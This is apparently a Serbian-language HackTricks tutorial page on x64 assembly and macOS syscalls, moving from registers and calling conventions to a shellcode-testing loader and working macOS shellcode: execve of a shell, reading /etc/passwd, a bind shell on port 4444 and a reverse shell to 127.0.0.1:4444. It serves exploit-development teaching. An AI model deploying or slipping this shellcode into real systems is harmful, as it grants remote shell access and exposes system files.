# <span class="translation-source-anchor" id="introduction-to-x64"></span>Uvod u x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Uvod u x64**

x64, poznat i kao x86-64 ili AMD64, predstavlja 64-bitno proširenje arhitekture skupa instrukcija x86. I dalje je široko zastupljen u računarskim sistemima za desktop i serversku upotrebu i predstavlja arhitekturu koju koriste Mac računari zasnovani na Intelovim procesorima; Mac računari sa Apple silicon čipovima umesto toga koriste arm64. Intelovi priručnici za arhitekturu definišu registre, skup instrukcija i režime rada koji su ukratko prikazani u nastavku. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Registri**

x64 proširuje arhitekturu x86 i sadrži **16 registara opšte namene** označenih kao `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` i od `r8` do `r15`. Svaki od njih može da čuva vrednost od **64 bita** (8 bajtova). Ovi registri imaju i 32-bitne, 16-bitne i 8-bitne podregistre, radi kompatibilnosti i obavljanja određenih zadataka.

1. **`rax`** – Tradicionalno se koristi za **povratne vrednosti** funkcija.
2. **`rbx`** – Često se koristi kao **bazni registar** za operacije sa memorijom.
3. **`rcx`** – Često se koristi za **brojače petlji**.
4. **`rdx`** – Koristi se za različite namene, uključujući proširene aritmetičke operacije.
5. **`rbp`** – **Bazni pokazivač** okvira steka.
6. **`rsp`** – **Pokazivač steka**, koji prati vrh steka.
7. **`rsi`** i **`rdi`** – Koriste se kao indeksi **izvora** i **odredišta** u operacijama sa nizovima i memorijom.
8. **`r8`** do **`r15`** – Dodatni registri opšte namene uvedeni u x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Konvencija pozivanja**

Konvencija pozivanja u x64 razlikuje se u zavisnosti od operativnog sistema. Na primer:

- **Windows**: Prva **četiri parametra** prosleđuju se u registrima **`rcx`**, **`rdx`**, **`r8`** i **`r9`**. Dodatni parametri stavljaju se na stek. Povratna vrednost nalazi se u registru **`rax`**.
- **System V (često se koristi u sistemima sličnim UNIX-u)**: Prvih **šest celobrojnih parametara ili parametara pokazivača** prosleđuje se u registrima **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, i **`r9`**. Povratna vrednost takođe se nalazi u registru **`rax`**.

Ako funkcija ima više od šest ulaznih argumenata, **preostali se prosleđuju preko steka**. **RSP**, pokazivač steka, mora biti **poravnat na 16 bajtova**, što znači da adresa na koju pokazuje mora biti deljiva sa 16 pre svakog poziva. To znači da bismo obično morali da obezbedimo da je RSP pravilno poravnat u našem shellcode-u pre nego što pozovemo funkciju. Međutim, u praksi sistemski pozivi često funkcionišu čak i kada ovaj uslov nije ispunjen.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Konvencija pozivanja u Swiftu

Swift ima sopstvenu **konvenciju pozivanja** koja se može pronaći na [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Uobičajene instrukcije**

Instrukcije x64 imaju bogat skup, uz očuvanje kompatibilnosti sa ranijim x86 instrukcijama i uvođenje novih.

- **`mov`**: **Premešta** vrednost iz jednog **registra** ili **memorijske lokacije** u drugi.
  - Primer: `mov rax, rbx` — Premešta vrednost iz `rbx` u `rax`.
- **`push`** i **`pop`**: Postavljaju vrednosti na **stek** ili ih uklanjaju sa njega.
  - Primer: `push rax` — Stavlja vrednost iz `rax` na stek.
  - Primer: `pop rax` — Uklanja vrednost sa vrha steka i smešta je u `rax`.
- **`add`** i **`sub`**: Operacije **sabiranja** i **oduzimanja** .
  - Primer: `add rax, rcx` — Sabira vrednosti u `rax` i `rcx` i smešta rezultat u `rax`.
- **`mul`** i **`div`**: Operacije **množenja** i **deljenja** . Napomena: ove instrukcije imaju specifična pravila za korišćenje operanada.
- **`call`** i **`ret`**: Koriste se za **pozivanje** funkcija i **povratak iz njih**.
- **`int`**: Koristi se za pokretanje softverskog **prekida**. Na primer, `int 0x80` se koristio za sistemske pozive u 32-bitnom Linuxu za x86.
- **`cmp`**: **Upoređuje** dve vrednosti i postavlja zastavice CPU-a na osnovu rezultata.
  - Primer: `cmp rax, rdx` — Upoređuje `rax` sa `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...**: Instrukcije za **uslovni skok** koje menjaju tok izvršavanja na osnovu rezultata prethodne instrukcije `cmp` ili testiranja.
  - Primer: Nakon instrukcije `cmp rax, rdx`, `je label` — Skače na `label` ako je `rax` jednak `rdx`.
- **`syscall`**: Koristi se za **sistemske pozive** u nekim x64 sistemima (kao što je savremeni Unix).
- **`sysenter`**: Optimizovana instrukcija za **sistemske pozive** na nekim platformama.

### <span class="translation-source-anchor" id="function-prologue"></span>**Prolog funkcije**

1. **Sačuvajte stari bazni pokazivač na stek**: `push rbp` (čuva bazni pokazivač pozivaoca)
2. **Premestite trenutni pokazivač steka u bazni pokazivač**: `mov rbp, rsp` (postavlja novi bazni pokazivač za trenutnu funkciju)
3. **Rezervišite prostor na steku za lokalne promenljive**: `sub rsp, <size>` (gde je `<size>` broj potrebnih bajtova)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Završni deo funkcije**

1. **Premestite trenutni bazni pokazivač u pokazivač steka**: `mov rsp, rbp` (oslobađa prostor lokalnih promenljivih)
2. **Uklonite stari bazni pokazivač sa steka**: `pop rbp` (vraća bazni pokazivač pozivaoca)
3. **Vratite se**: `ret` (vraća kontrolu pozivaocu)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>sistemski pozivi

Postoje različite klase sistemskih poziva; [**možete ih pronaći ovde**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**:**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Zatim, brojeve pojedinačnih sistemskih poziva možete pronaći [**na ovoj URL adresi**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)**:**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Dakle, da biste pozvali sistemski poziv `open` (**5**) iz **klase Unix/BSD** , potrebno je da mu dodate: `0x2000000`

Dakle, broj sistemskog poziva za pozivanje funkcije open bio bi `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Шелкодови

Kompajliranje:

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Izdvajanje bajtova:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>C kod za testiranje shellcode-a</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Šel

Sledeći minimalni primeri pozivaju `execve` koristeći konvenciju sistemskih poziva macOS-a za x86-64:

Odgovarajuću implementaciju za ARM64 i njen izvorni shellcode potražite na stranici [Osnovni asembler za ARM64](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Čitanje pomoću cat

Cilj je da se izvrši `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`, pa je drugi argument (x1) niz parametara (što u memoriji znači da je to stek adresa).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Pozivanje komande pomoću sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Šel za povezivanje

Bind shell sa [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) na **portu 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Obrnuta ljuska

Obrnuta ljuska sa [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Obrnuta ljuska ka **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Intel – Intelovi priručnici za programere softvera za Intel 64 i IA-32 arhitekture](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm – macOS TCP bind shell na portu 4444 (shellcode bez nultih bajtova)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm – shellcode za obrnutu ljusku na macOS-u 127.0.0.1:4444](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
